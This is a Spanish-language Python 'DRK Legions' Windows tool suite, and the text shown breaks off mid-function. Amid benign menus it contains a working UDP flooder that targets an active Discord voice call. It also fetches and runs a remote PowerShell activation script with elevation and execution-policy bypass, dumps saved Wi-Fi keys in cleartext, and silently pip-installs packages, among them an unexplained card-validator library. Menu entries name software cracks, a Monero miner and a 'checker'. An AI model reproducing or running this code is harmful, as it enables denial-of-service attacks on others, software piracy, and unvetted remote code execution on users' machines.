import os
import sys
import time
import subprocess
import msvcrt
import urllib.request
import webbrowser
import socket
import platform
import winsound
import json
import re
import random
import string
import statistics
import threading
import base64
import hashlib
import psutil
import shutil
import tempfile
from concurrent.futures import ThreadPoolExecutor

# ==========================================
# 依存関係の自動インストール / АВТОУСТАНОВКА ЗАВИСИМОСТЕЙ
# ==========================================
def _deps():
    libs = ["rich", "psutil", "speedtest-cli", "requests", "cardvalidator-lite"]
    falta = []
    for l in libs:
        try: __import__(l.replace("-", "_"))
        except ImportError: falta.append(l)
    if falta:
        print(f"[*] Instalando dependencias necesarias: {', '.join(falta)}...")
        try: subprocess.check_call([sys.executable, "-m", "pip", "install", *falta, "-q"], creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0))
        except: pass

_deps()

from rich.console import Console
from rich.panel import Panel
from rich.table import Table
from rich.align import Align
from rich.theme import Theme
from rich.live import Live
from rich.spinner import Spinner
from rich.text import Text
from rich.box import DOUBLE, ROUNDED
from rich.progress import Progress, SpinnerColumn, BarColumn, TextColumn, DownloadColumn, TransferSpeedColumn
import requests

# ==========================================
# グローバル設定 / ГЛОБАЛЬНЫЕ НАСТРОЙКИ
# ==========================================
tema = Theme({"title": "bold red", "border": "bold magenta", "text": "bold white", "selected": "bold red", "success": "bold green", "error": "bold red", "dim": "dim white", "accent": "bold cyan", "key": "bold green"})
consola = Console(theme=tema)

_DIR = os.path.join(os.environ.get("LOCALAPPDATA", os.path.expanduser("~")), "DRKLegions")
_LOG = os.path.join(_DIR, "audit.log")

def _prep():
    os.makedirs(_DIR, exist_ok=True)
    return _DIR

def _log(msg):
    try:
        _prep()
        with open(_LOG, "a", encoding="utf-8") as f: f.write(f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] {msg}\n")
    except: pass

# Sonidos
def s_nav(): 
    try: winsound.Beep(1000, 30)
    except: pass

def s_enter():
    try:
        winsound.Beep(1500, 40)
        time.sleep(0.02)
        winsound.Beep(2000, 40)
    except: pass

def s_err(): 
    try: 
        winsound.Beep(400, 100)
        time.sleep(0.05)
        winsound.Beep(300, 150)
    except: pass

def s_ok():
    try:
        winsound.Beep(1200, 80)
        time.sleep(0.05)
        winsound.Beep(1500, 80)
        time.sleep(0.05)
        winsound.Beep(1800, 120)
    except: pass

def cls():
    try:
        os.system('cls' if os.name == 'nt' else 'clear')
        consola.clear()
    except: pass

# ==========================================
# 非同期IP / АСИНХРОННЫЙ IP
# ==========================================
_IP = {"v": "resolviendo...", "ok": False}
_LOCK = threading.Lock()

def _res_ip():
    try: val = urllib.request.urlopen('https://api.ipify.org', timeout=4).read().decode('utf8').strip()
    except: val = "sin conexión"
    with _LOCK:
        _IP["v"] = val
        _IP["ok"] = True

def _start_ip():
    threading.Thread(target=_res_ip, daemon=True).start()

def _get_ip():
    with _LOCK: return _IP["v"]

def _sysinfo():
    try: u = os.getlogin()
    except: u = os.environ.get("USERNAME", "unk")
    try: h = socket.gethostname()
    except: h = "unk"
    return f"IP: {_get_ip()} | User: {u} | PC: {h} | OS: {platform.system()} {platform.release()}"

# ==========================================
# アクション管理 / СИСТЕМА ДЕЙСТВИЙ
# ==========================================
class _Opt:
    __slots__ = ("id", "lbl", "fn", "admin", "impl")
    def __init__(self, i, l, f, a=False, imp=True):
        self.id, self.lbl, self.fn, self.admin, self.impl = i, l, f, a, imp

_REG = {}

def acc(i, l, admin=False):
    def deco(f):
        _REG[i] = _Opt(i, l, f, admin)
        return f
    return deco

MENU_PRINCIPAL = [("nav.prog", " Programas"), ("nav.osint", "OSINT TOOLS"), ("nav.ayuda", "¿Como funciona?"), ("nav.otras", "OTRAS..."), ("nav.salir", " Salir")]
MENU_PROGRAMAS = [("prog.hwid", "Activar Windows (HWID)"), ("prog.office", "Instalar Office 365"), ("prog.sql19", "SQL Server 2019"), ("prog.sql22", "SQL Server 2022"), ("prog.ssms18", "SSMS 2018"), ("prog.ssms22", "SSMS 2022"), ("prog.limp", "Limpiador de PC"), ("prog.speed", "Test de Velocidad"), ("prog.mon", "Monitor de Sistema"), ("nav.volver", "Volver")]

MENU_OSINT = [
    ("osint.ip", "IP Tracker"), 
    ("osint.wifi", "Extractor Wi-Fi"), 
    ("osint.head", "Headers HTTP"), 
    ("osint.ports", "Escáner Puertos"), 
    ("osint.mail", "Correos Temp"),
    ("atk.kill", "Matar Proceso"),
    ("atk.discord", "Tumbar Discord"),
    ("osint.chkr", "Checker Legions"),
    ("nav.volver", "Volver")
]

MENU_OTRAS = [("otras.ps", "Photoshop 2026"), ("otras.psact", "Activar Photoshop"), ("otras.fl", "FL Studio Crack"), ("otras.itunes", "iTunes"), ("otras.legions", "LegionsChecker"), ("otras.xmr", "XMR MINER"), ("otras.tg", "TELEGRAM Group"), ("otras.contact", "Contact Creator"), ("nav.volver", "Volver")]

_MENUS = {"MENÚ PRINCIPAL": MENU_PRINCIPAL, "PROGRAMAS": MENU_PROGRAMAS, "OSINT": MENU_OSINT, "OTRAS": MENU_OTRAS}

# ==========================================
# セキュリティハッシュ / ХЕШИ БЕЗОПАСНОСТИ
# ==========================================
_PINS = {"install.bat": "sha256:PENDIENTE", "OfficeSetup.exe": "sha256:PENDIENTE"}

def _nh(v):
    if not v: return None
    v = v.strip().lower()
    if v.startswith("sha256:"): v = v[7:]
    return v if re.fullmatch(r"[0-9a-f]{64}", v) else None

def _hash_file(p):
    h = hashlib.sha256()
    with open(p, "rb") as f:
        for b in iter(lambda: f.read(1 << 20), b""): h.update(b)
    return h.hexdigest()

def _down_ver(url, dest, esp, lbl=None):
    lbl = lbl or os.path.basename(dest)
    pin = _nh(esp)
    try:
        with Live(Spinner("dots", text=Text(f" Descargando {lbl}...", style="bold cyan")), refresh_per_second=10, transient=True):
            urllib.request.urlretrieve(url, dest)
    except Exception as e:
        _log(f"down fail {lbl}: {e}")
        s_err(); consola.print(f"[bold red][-] Error: {e}[/]")
        return False
    real = _hash_file(dest)
    _log(f"down {lbl} sha256={real} pin={pin or 'sin-pin'}")
    if pin is None:
        consola.print(f"[yellow][!] {lbl}: sin hash fijado.[/]")
        consola.print(f"    SHA256: [bold white]{real}[/]")
        return True
    if real != pin:
        try: os.remove(dest)
        except: pass
        s_err(); consola.print("[bold red][-] Hash inválido.[/]")
        return False
    consola.print("[bold green][+] Hash válido.[/]")
    return True

def _ps_elev(script, desc):
    enc = base64.b64encode(script.encode("utf-16-le")).decode("ascii")
    _log(f"elev req: {desc}")
    try:
        subprocess.run(["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", f"Start-Process powershell -ArgumentList '-NoProfile -ExecutionPolicy Bypass -EncodedCommand {enc}' -Verb RunAs -Wait"])
        _log(f"elev ok: {desc}")
        return True
    except Exception as e:
        _log(f"elev fail: {desc} {e}")
        s_err(); consola.print(f"[bold red][-] Error: {e}[/]")
        return False

def _exe_elev(ruta, desc):
    if not os.path.exists(ruta):
        s_err(); consola.print(f"[bold red][-] No existe: {ruta}[/]"); return False
    sha = _hash_file(ruta)
    _log(f"elev: {desc} sha256={sha}")
    try:
        subprocess.run(["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", f"Start-Process -FilePath '{ruta}' -Verb RunAs -Wait"])
        return True
    except Exception as e:
        s_err(); consola.print(f"[bold red][-] Error: {e}[/]")
        return False

# ==========================================
# UI インターフェース / ИНТЕРФЕЙС
# ==========================================
def _banner():
    b = """
 ██████╗ ██████╗ ██╗  ██╗    ██╗     ███████╗ ██████╗ ██╗ ██████╗ ███╗   ██╗███████╗
 ██╔══██╗██╔══██╗██║ ██╔╝    ██║     ██╔════╝██╔════╝ ██║██╔═══██╗████╗  ██║██╔════╝
 ██║  ██║██████╔╝█████╔╝     ██║     █████╗  ██║  ███╗██║██║   ██║██╔██╗ ██║███████╗
 ██║  ██║██╔══██╗██╔═██╗     ██║     ██╔══╝  ██║   ██║██║██║   ██║██║╚██╗██║╚════██║
 ██████╔╝██║  ██║██║  ██╗    ███████╗███████╗╚██████╔╝██║╚██████╔╝██║ ╚████║███████║
 ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝    ╚══════╝╚══════╝ ╚═════╝ ╚═╝ ╚═════╝ ╚═╝  ╚═══╝╚══════╝
    """
    return Panel(Align.center(Text.assemble(Text(b, style="bold red"), "\n", Text("Suite de Herramientas y Utilidades", style="bold magenta"))), border_style="border", box=DOUBLE, expand=True)

def _head(t, st="bold cyan"):
    g = Table.grid(expand=True)
    g.add_column()
    g.add_row(_banner())
    g.add_row(Panel(Align.center(Text(t, style=st)), border_style="border", box=ROUNDED, expand=True))
    consola.print(g)

def _keys(lst):
    k = {}
    n = 0
    for i, l in lst:
        if i in {"nav.volver", "nav.salir"}: k["0"] = (i, l)
        else:
            n += 1
            if n > 9: raise ValueError("Menú excede 9 items")
            k[str(n)] = (i, l)
    return k

def _menu_p(t, opcs):
    tb = Table(show_header=False, box=None, expand=True, padding=(0, 2))
    for i in range(4): tb.add_column(f"C{i}", justify="right" if i%2==0 else "left", width=4 if i%2==0 else None)
    tb.add_row("", Text(f"--- {t} ---", style="bold underline magenta"), "", ""); tb.add_row("", "", "", "")
    items = list(opcs.items())
    for i in range(0, len(items), 2):
        k1, v1 = items[i]
        r = [Text(f"[{k1}]", style="key"), Text(v1, style="text")]
        if i+1 < len(items):
            k2, v2 = items[i+1]
            r += [Text(f"[{k2}]", style="key"), Text(v2, style="text")]
        else: r += ["", ""]
        tb.add_row(*r)
    return Panel(tb, border_style="border", box=ROUNDED, expand=True, padding=(1,2))

def _footer():
    return Panel(Align.center(Text(f"{_sysinfo()} | [0] Salir o Volver | Ctrl+C Salir", style="dim")), border_style="border", box=ROUNDED, expand=True)

def _draw(t, opcs):
    r = Table.grid(expand=True); r.add_column()
    r.add_row(_banner()); r.add_row(_menu_p(t, opcs)); r.add_row(_footer())
    return r

def _read_key():
    try: raw = msvcrt.getch()
    except: return ""
    if raw in (b'\xe0', b'\x00'):
        if msvcrt.kbhit(): msvcrt.getch()
        return ""
    try: return raw.decode('utf-8').upper()
    except: return ""

def _nav(t, lst):
    keys = _keys(lst)
    vis = {k: v[1] for k, v in keys.items()}
    cls()
    with Live(console=consola, refresh_per_second=4, screen=True) as live:
        while True:
            live.update(_draw(t, vis))
            if msvcrt.kbhit():
                k = _read_key()
                if k in keys: 
                    s_enter() # Sonido al elegir
                    return keys[k][0]
                elif k == '\x1b': return "nav.salir"
                elif k == '\x03': raise KeyboardInterrupt
            time.sleep(0.05)

def _pausa():
    consola.print("\n[dim]Presioná cualquier tecla para continuar...[/]")
    try:
        if msvcrt.kbhit(): msvcrt.getch()
        msvcrt.getch()
    except: pass

# ==========================================
# スプラッシュ / ЗАСТАВКА
# ==========================================
def _splash():
    cls()
    consola.print(_banner())
    consola.print(Align.center(Text("Iniciando Sistema...", style="bold magenta")))
    consola.print()
    with Progress(SpinnerColumn(), BarColumn(bar_width=40, style="red", complete_style="green"), TextColumn("[progress.percentage]{task.percentage:>3.0f}%"), console=consola) as p:
        t1 = p.add_task("[cyan]Verificando entorno...", total=100)
        while not p.finished: p.update(t1, advance=2); time.sleep(0.02)
        t2 = p.add_task("[cyan]Cargando módulos...", total=100)
        while not p.finished: p.update(t2, advance=5); time.sleep(0.03)
    consola.print("\n[bold green]✔ Entorno listo.[/]")
    time.sleep(0.5)
    cls()

# ==========================================
# アクション: プログラム / ДЕЙСТВИЯ: ПРОГРАММЫ
# ==========================================
@acc("prog.hwid", "Activar Windows (HWID)")
def a_hwid():
    cls()
    _head("ACTIVACIÓN DE WINDOWS POR HWID")
    consola.print("[dim]Llamando al script oficial de MAS...[/]")
    
    script = '& ([ScriptBlock]::Create((irm https://get.activated.win))) /HWID'
    ok = _ps_elev(script, "HWID")
    _log(f"hwid res={ok}")
    if ok: s_ok(); consola.print("[bold green][+] Activación solicitada.[/]")
    else: s_err(); consola.print("[bold red][-] Falló la activación.[/]")
    _pausa()

@acc("prog.office", "Instalar Office 365")
def a_office():
    cls()
    _head("INSTALAR OFFICE 365")
    dest = os.path.join(_prep(), "OfficeSetup.exe")
    if _down_ver("https://go.microsoft.com/fwlink/?linkid=2264705&clcid=0x40A&culture=es-es&country=es", dest, _PINS.get("OfficeSetup.exe", "sha256:PENDIENTE"), "OfficeSetup.exe"):
        consola.print(f"[bold green][+] Guardado en {dest}[/]")
        _exe_elev(dest, "Office")
    _pausa()

@acc("prog.sql19", "SQL Server 2019")
def a_sql19():
    cls()
    _head("SQL SERVER 2019")
    dest = os.path.join(_prep(), "SQL2019.exe")
    if _down_ver("https://download.microsoft.com/download/926a8db2-3ad9-444c-8b37-8376e9256e9d/SQL2019-SSEI-Expr.exe", dest, "sha256:PENDIENTE", "SQL2019.exe"):
        consola.print(f"[bold green][+] Guardado en {dest}[/]")
        _exe_elev(dest, "SQL Server 2019")
    _pausa()

@acc("prog.sql22", "SQL Server 2022")
def a_sql22():
    cls()
    _head("SQL SERVER 2022")
    dest = os.path.join(_prep(), "SQL2022.exe")
    if _down_ver("https://go.microsoft.com/fwlink/?linkid=866658", dest, "sha256:PENDIENTE", "SQL2022.exe"):
        consola.print(f"[bold green][+] Guardado en {dest}[/]")
        _exe_elev(dest, "SQL Server 2022")
    _pausa()

@acc("prog.ssms18", "SSMS 2018")
def a_ssms18():
    cls()
    _head("SSMS 2018")
    dest = os.path.join(_prep(), "SSMS2018.exe")
    if _down_ver("https://download.microsoft.com/download/8/a/8/8a8073d2-2e00-472b-9a18-88361d105915/SSMS-Setup-ENU.exe", dest, "sha256:PENDIENTE", "SSMS2018.exe"):
        _exe_elev(dest, "SSMS 2018")
    _pausa()

@acc("prog.ssms22", "SSMS 2022")
def a_ssms22():
    cls()
    _head("SSMS 2022")
    dest = os.path.join(_prep(), "SSMS2022.exe")
    if _down_ver("https://aka.ms/ssmsfullsetup", dest, "sha256:PENDIENTE", "SSMS2022.exe"):
        _exe_elev(dest, "SSMS 2022")
    _pausa()

@acc("prog.limp", "Limpiador de PC")
def a_limp():
    cls()
    _head("LIMPIADOR DE PC")
    import tempfile, shutil
    td = tempfile.gettempdir()
    el, er = 0, 0
    with Live(Spinner("dots", text=Text(" Borrando temporales...", style="bold yellow")), refresh_per_second=10, transient=True):
        for root, _, files in os.walk(td, onerror=lambda e: None):
            for f in files:
                try: os.remove(os.path.join(root, f)); el += 1
                except: er += 1
        for s in (("Google", "Chrome", "User Data", "Default", "Cache"), ("Microsoft", "Edge", "User Data", "Default", "Cache")):
            try: shutil.rmtree(os.path.join(os.environ.get("LOCALAPPDATA", ""), *s), ignore_errors=True)
            except: pass
    s_ok()
    consola.print(f"[bold green][+] Limpieza completada: {el} borrados ({er} omitidos)[/]")
    _log(f"limp: el={el} er={er}")
    _pausa()

@acc("prog.speed", "Test de Velocidad")
def a_speed():
    cls()
    est = {"f": "conectando", "i": time.time(), "s": None, "p": None, "d": None, "u": None, "e": None}
    def medir():
        try:
            import speedtest
            st = speedtest.Speedtest()
            est["f"] = "buscando"
            st.get_best_server()
            est["s"] = dict(st.results.server or {})
            est["p"] = st.results.ping
            est["f"] = "descarga"
            est["d"] = st.download() / 1_000_000
            est["f"] = "subida"
            est["u"] = st.upload() / 1_000_000
            est["f"] = "listo"
        except Exception as e:
            est["e"] = str(e)
            est["f"] = "error"
    threading.Thread(target=medir, daemon=True).start()
    
    try:
        with Live(console=consola, refresh_per_second=12, screen=True) as live:
            while est["f"] not in ("listo", "error"):
                live.update(_panel_prog(est))
                time.sleep(0.08)
            if est["e"]:
                s_err()
                live.update(_panel_err(est["e"]))
                _wait_key()
                return
            est["exportado"] = _exp_speed(est)
            live.update(_panel_res(est))
            s_ok()
            _wait_key()
    except KeyboardInterrupt: pass

def _wait_key():
    try:
        while not msvcrt.kbhit(): time.sleep(0.05)
        msvcrt.getch()
    except: pass

def _exp_speed(est):
    try:
        _prep()
        ruta = os.path.join(_DIR, "speedtest.json")
        with open(ruta, "w", encoding="utf-8") as f:
            json.dump({"s": est["s"], "p": round(est["p"], 2), "d": round(est["d"], 2), "u": round(est["u"], 2), "fecha": time.strftime("%Y-%m-%d %H:%M:%S")}, f, indent=2)
        return ruta
    except: return None

_A_BAR = 34

def _esc(v):
    for t in (1, 2, 5, 10, 25, 50, 100, 250, 500, 1000, 2500, 5000, 10000):
        if v <= t: return t
    return 10000

def _cal(m):
    if m >= 200: return "Excelente", "bold green"
    if m >= 50: return "Muy buena", "green"
    if m >= 15: return "Buena", "cyan"
    if m >= 5: return "Regular", "yellow"
    return "Lenta", "red"

def _fmt(m):
    return f"{m/1000:.2f} Gbps" if m >= 1000 else f"{m:.1f} Mbps"

def _bval(l, v, ref, st="bold green"):
    fr = 0.0 if ref <= 0 else min(1.0, v / ref)
    ll = int(round(fr * _A_BAR))
    tx = Text()
    tx.append(f"{l:<9}", style="bold magenta")
    tx.append("█" * ll, style=st)
    tx.append("░" * (_A_BAR - ll), style="dim")
    tx.append(f" {_fmt(v):>11}", style="bold white")
    return tx

def _besp(l, d, st="bold yellow"):
    bl = 9
    rec = _A_BAR - bl
    per = 2 * rec if rec > 0 else 1
    p = int(d) % per
    pos = p if p <= rec else per - p
    tx = Text()
    tx.append(f"{l:<9}", style="bold magenta")
    for i in range(_A_BAR):
        act = pos <= i < pos + bl
        tx.append("█" if act else "░", style=st if act else "dim")
    tx.append(" midiendo...", style="dim")
    return tx

def _panel_prog(est):
    srv = est.get("s") or {}
    ref = _esc(max(est.get("d") or 0, est.get("u") or 0, 10))
    d = int((time.time() - est["i"]) * 14)
    cab = Table(show_header=False, box=None, expand=True, padding=(0, 1))
    cab.add_column("k", style="dim", width=13, no_wrap=True); cab.add_column("v")
    cab.add_row("Servidor", Text(srv.get("name") or "buscando...", style="bold cyan"))
    cab.add_row("Proveedor", Text(" — ".join(x for x in (srv.get("sponsor"), srv.get("country")) if x) or "—", style="white"))
    if est.get("p") is not None: cab.add_row("Ping", Text(f"{est['p']:.1f} ms", style="bold green"))
    cab.add_row("Transcurrido", Text(f"{time.time()-est['i']:.1f} s", style="dim"))
    
    bar = Table.grid(expand=True); bar.add_column()
    if est.get("d") is None: bar.add_row(_besp("Descarga", d) if est["f"] == "descarga" else Text("Descarga en espera", style="dim"))
    else: bar.add_row(_bval("Descarga", est["d"], ref))
    if est.get("u") is None: bar.add_row(_besp("Subida", d, "bold magenta") if est["f"] == "subida" else Text("Subida en espera", style="dim"))
    else: bar.add_row(_bval("Subida", est["u"], ref, "bold magenta"))
    
    fases = {"conectando": "Conectando...", "buscando": "Buscando servidor...", "descarga": "Midiendo descarga...", "subida": "Midiendo subida..."}
    pie = Text(f"  {fases.get(est['f'], '')}", style="bold yellow")
    
    body = Table.grid(expand=True); body.add_column()
    body.add_row(bar); body.add_row(Text("")); body.add_row(pie)
    
    r = Table.grid(expand=True); r.add_column()
    r.add_row(_banner()); r.add_row(Panel(cab, border_style="border", box=ROUNDED, expand=True, padding=(1, 2)))
    r.add_row(Panel(body, title="[bold cyan]TEST[/]", border_style="border", box=ROUNDED, expand=True, padding=(1, 2)))
    r.add_row(_footer())
    return r

def _panel_res(dt):
    dn, up = dt["d"], dt["u"]
    ref = _esc(max(dn, up, 1))
    srv = dt.get("s") or {}
    cd, ed = _cal(dn); cu, eu = _cal(up)
    cab = Table(show_header=False, box=None, expand=True, padding=(0, 1))
    cab.add_column("k", style="dim", width=13, no_wrap=True); cab.add_column("v")
    cab.add_row("Servidor", Text(srv.get("name") or "—", style="bold cyan"))
    cab.add_row("Proveedor", Text(srv.get("sponsor") or "—", style="white"))
    cab.add_row("Ubicación", Text(" / ".join(x for x in (srv.get("country"), srv.get("cc")) if x) or "—", style="white"))
    cab.add_row("Ping", Text(f"{dt['p']:.1f} ms", style="bold green"))
    cab.add_row("Escala", Text(f"0 – {_fmt(ref)}", style="dim"))
    
    med = Table.grid(expand=True); med.add_column()
    med.add_row(_bval("Descarga", dn, ref, ed)); med.add_row(Text(f"          {dn/8:.2f} MB/s   ·   {cd}", style=ed)); med.add_row(Text(""))
    med.add_row(_bval("Subida", up, ref, eu)); med.add_row(Text(f"          {up/8:.2f} MB/s   ·   {cu}", style=eu)); med.add_row(Text(""))
    if dt.get("exportado"): med.add_row(Text(f"Exportado: {dt['exportado']}", style="dim"))
    med.add_row(Text("Presioná cualquier tecla para volver", style="dim"))
    
    r = Table.grid(expand=True); r.add_column()
    r.add_row(_banner()); r.add_row(Panel(cab, title="[bold cyan]INFO[/]", border_style="border", box=ROUNDED, expand=True, padding=(1, 2)))
    r.add_row(Panel(med, title="[bold cyan]RESULTADO[/]", border_style="border", box=ROUNDED, expand=True, padding=(1, 2)))
    r.add_row(_footer())
    return r

def _panel_err(msg):
    det = Table.grid(expand=True); det.add_column()
    det.add_row(Text(f"Error: {msg}", style="bold red")); det.add_row(Text(""))
    det.add_row(Text("Presioná cualquier tecla para volver", style="dim"))
    r = Table.grid(expand=True); r.add_column()
    r.add_row(_banner()); r.add_row(Panel(det, title="[bold red]ERROR[/]", border_style="border", box=ROUNDED, expand=True, padding=(1, 2)))
    r.add_row(_footer())
    return r

@acc("prog.mon", "Monitor de Sistema")
def a_mon():
    cls()
    try:
        with Live(console=consola, refresh_per_second=2, screen=True) as live:
            while True:
                c = psutil.cpu_percent()
                r = psutil.virtual_memory().percent
                raiz = os.environ.get("SystemDrive", "C:") + "\\"
                d = psutil.disk_usage(raiz).percent
                t = Table(title="[bold cyan]MONITOR[/]", expand=True)
                t.add_column("Comp", style="bold magenta"); t.add_column("Uso", style="bold green"); t.add_column("Est", style="bold white")
                t.add_row("CPU", f"{c}%", "Normal" if c < 80 else "Alto")
                t.add_row("RAM", f"{r}%", "Normal" if r < 80 else "Alto")
                t.add_row("Disco", f"{d}%", "Normal" if d < 90 else "Lleno")
                ft = Text("\nPresiona una tecla para salir", style="dim")
                l = Table.grid(expand=True); l.add_column()
                l.add_row(_banner()); l.add_row(t); l.add_row(ft)
                live.update(l)
                if msvcrt.kbhit(): msvcrt.getch(); break
                time.sleep(0.5)
    except KeyboardInterrupt: pass
    cls()

# ==========================================
# OSINT Y ATAQUES DE RED
# ==========================================
@acc("osint.ip", "IP Tracker")
def o_ip():
    cls(); _head("IP TRACKER")
    ip = consola.input("[yellow]IP (Enter = tuya): [/]").strip()
    try:
        with Live(Spinner("dots", text=Text(" Consultando...", style="bold cyan")), refresh_per_second=10, transient=True):
            r = requests.get(f"http://ip-api.com/json/{ip}", timeout=6).json()
        if r.get('status') == 'success':
            t = Table(title=f"IP: {r['query']}")
            t.add_column("Dato", style="cyan"); t.add_column("Valor", style="green")
            for l, c in (("País", "country"), ("Región", "regionName"), ("Ciudad", "city"), ("ISP", "isp"), ("Zona", "timezone")):
                t.add_row(l, str(r.get(c, "-")))
            consola.print(t); s_ok()
            _exp_json(f"ip_{r['query'].replace(':', '-')}.json", r)
        else: consola.print("[red]Sin info.[/]")
    except: s_err()
    _pausa()

def _exp_json(n, d):
    try:
        _prep()
        with open(os.path.join(_DIR, n), "w", encoding="utf-8") as f: json.dump(d, f, indent=2)
        consola.print(f"[dim]Exportado: {os.path.join(_DIR, n)}[/]")
    except: pass

@acc("osint.wifi", "Extractor Wi-Fi")
def o_wifi():
    cls(); _head("EXTRACTOR WI-FI")
    try:
        data = subprocess.check_output(["netsh", "wlan", "show", "profiles"]).decode('utf-8', errors='ignore')
        pfs = re.findall(r"Perfil de todos los usuarios\s*:\s*(.*)", data) or re.findall(r"All User Profile\s*:\s*(.*)", data)
        if pfs:
            t = Table(title="Redes"); t.add_column("Red", style="cyan"); t.add_column("Clave", style="green")
            for p in pfs:
                p = p.strip()
                try:
                    rs = subprocess.check_output(["netsh", "wlan", "show", "profile", p, "key=clear"]).decode('utf-8', errors='ignore')
                    m = re.search(r"Contenido de la clave\s*:\s*(.*)", rs) or re.search(r"Key Content\s*:\s*(.*)", rs)
                    cl = m.group(1).strip() if m else "Sin clave"
                except: cl = "Error"
                t.add_row(p, cl)
            consola.print(t); s_ok()
        else: consola.print("[yellow]No hay redes.[/]")
    except: s_err()
    _pausa()

@acc("osint.head", "Headers HTTP")
def o_head():
    cls(); _head("HEADERS")
    u = consola.input("[yellow]Dominio: [/]").strip()
    if not u: return
    if not u.startswith("http"): u = "https://" + u
    try:
        with Live(Spinner("dots", text=Text(" Solicitando...", style="bold cyan")), refresh_per_second=10, transient=True):
            r = requests.head(u, timeout=8, allow_redirects=True)
        t = Table(title="Headers"); t.add_column("Header", style="cyan"); t.add_column("Valor", style="green")
        for k, v in r.headers.items(): t.add_row(k, v)
        consola.print(t); s_ok()
    except: s_err()
    _pausa()

@acc("osint.ports", "Escáner Puertos")
def o_ports():
    cls(); _head("ESCÁNER")
    tg = consola.input("[yellow]IP/Dominio: [/]").strip()
    if not tg: return
    sv = {21:"FTP",22:"SSH",23:"Telnet",25:"SMTP",53:"DNS",80:"HTTP",110:"POP3",143:"IMAP",443:"HTTPS",445:"SMB",3306:"MySQL",3389:"RDP",5432:"PostgreSQL",8080:"HTTP-Alt",8443:"HTTPS-Alt"}
    def p_scan(p):
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                s.settimeout(0.6); return p, s.connect_ex((tg, p)) == 0
        except: return p, False
    ab = []
    with Live(Spinner("dots", text=Text(f" Escaneando...", style="bold cyan")), refresh_per_second=10, transient=True):
        with ThreadPoolExecutor(max_workers=128) as pool:
            for p, a in pool.map(p_scan, list(sv)): 
                if a: ab.append(p)
    t = Table(title=f"Scan: {tg}"); t.add_column("Puerto", style="cyan"); t.add_column("Servicio", style="magenta"); t.add_column("Est", style="green")
    for p in sorted(ab): t.add_row(str(p), sv.get(p, "unk"), "[bold green]Abierto[/]")
    if not ab: t.add_row("-", "-", "[bold red]Ninguno[/]")
    consola.print(t); s_ok()
    _pausa()

@acc("osint.mail", "Correos Temp")
def o_mail():
    cls(); _head("CORREO TEMP")
    try:
        with Live(Spinner("dots", text=Text(" Generando...", style="bold cyan")), refresh_per_second=10, transient=True):
            r = requests.get("https://api.mail.tm/domains", timeout=8).json()
            dom = r['hydra:member'][0]['domain']
            nm = ''.join(random.choices(string.ascii_lowercase + string.digits, k=10))
            em = f"{nm}@{dom}"
            pw = "Password123!"
            requests.post("https://api.mail.tm/accounts", json={"address": em, "password": pw}, timeout=8)
        t = Table(title="Generado"); t.add_column("Email", style="cyan"); t.add_column("Pass", style="green")
        t.add_row(em, pw); consola.print(t)
        consola.print("[dim]Usa mail.tm para leer.[/]"); s_ok()
    except: s_err()
    _pausa()

@acc("atk.kill", "Matar Proceso")
def a_kill():
    cls(); _head("PROCESS KILLER")
    procesos = []
    for p in psutil.process_iter(['pid', 'name']):
        procesos.append(p.info)
    
    t = Table(title="Procesos Activos")
    t.add_column("PID", style="cyan"); t.add_column("Nombre", style="green")
    for p in procesos[:30]:
        t.add_row(str(p['pid']), p['name'])
    consola.print(t)
    
    pid = consola.input("\n[yellow]Ingresa el PID a matar (o Enter para cancelar): [/]").strip()
    if not pid.isdigit(): return
    try:
        p = psutil.Process(int(pid))
        p.terminate()
        s_ok(); consola.print(f"[bold green][+] Proceso {pid} terminado.[/]")
    except Exception as e:
        s_err(); consola.print(f"[bold red][-] Error: {e}[/]")
    _pausa()

@acc("atk.discord", "Tumbar Discord")
def a_discord():
    cls(); _head("DISCORD CALL FLOODER")
    consola.print("[bold yellow]⚠ ADVERTENCIA: Satura la red y puede violar los ToS.[/]")
    
    consola.print("[dim]Escaneando procesos de Discord para encontrar la llamada...[/]")
    
    target_ip = None
    target_port = None
    
    try:
        for conn in psutil.net_connections(kind='udp'):
            if conn.raddr:
                if 50000 <= conn.raddr.port <= 50099 or 19294 <= conn.raddr.port <= 19300:
                    target_ip = conn.raddr.ip
                    target_port = conn.raddr.port
                    break
                    
        if not target_ip:
            consola.print("[yellow][!] No se encontró ninguna llamada activa automáticamente.[/]")
            target_ip = consola.input("[yellow]Ingresa la IP del servidor de voz: [/]").strip()
            if not target_ip: return
            try: target_port = int(consola.input("[yellow]Puerto UDP (ej. 50000): [/]").strip() or "50000")
            except: return
        else:
            consola.print(f"[bold green][+] Llamada detectada: {target_ip}:{target_port}[/]")
            
    except Exception as e:
        consola.print(f"[red]Error escaneando red: {e}[/]")
        return

    try:
        hilos = int(consola.input("[yellow]Hilos de ataque (ej. 100): [/]").strip() or "100")
        paquetes_por_hilo = int(consola.input("[yellow]Paquetes por hilo (ej. 1000): [/]").strip() or "1000")
    except: return

    consola.print(f"\n[bold red]Iniciando ataque a {target_ip}:{target_port} con {hilos} hilos...[/]")
    consola.print("[dim]Presiona ENTER para detener el ataque.[/]")
    
    stop_attack = False
    contador = {"enviados": 0}

    def udp_flood():
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        payload = b'\x80\x78' + random._urandom(1022) 
        
        for _ in range(paquetes_por_hilo):
            if stop_attack: break
            try:
                s.sendto(payload, (target_ip, target_port))
                contador["enviados"] += 1
            except: pass
        s.close()

    hilos_list = []
    for _ in range(hilos):
        th = threading.Thread(target=udp_flood)
        th.daemon = True
        th.start()
        hilos_list.append(th)
        
    try:
        with Live(console=consola, refresh_per_second=4) as live:
            while not stop_attack:
                t = Table(title="[bold red]ATAQUE UDP EN PROGRESO[/]")
                t.add_column("Objetivo", style="cyan")
                t.add_column("Paquetes Enviados", style="green")
                t.add_row(f"{target_ip}:{target_port}", str(contador["enviados"]))
                live.update(t)
                
                if msvcrt.kbhit():
                    msvcrt.getch()
                    stop_attack = True
                time.sleep(0.1)
    except KeyboardInterrupt:
        stop_attack = True

    consola.print(f"[bold red][-] Ataque detenido. Total enviados: {contador['enviados']}[/]")
    _pausa()

# ---------- Ayuda del Checker ----------
def _ayuda_checker():
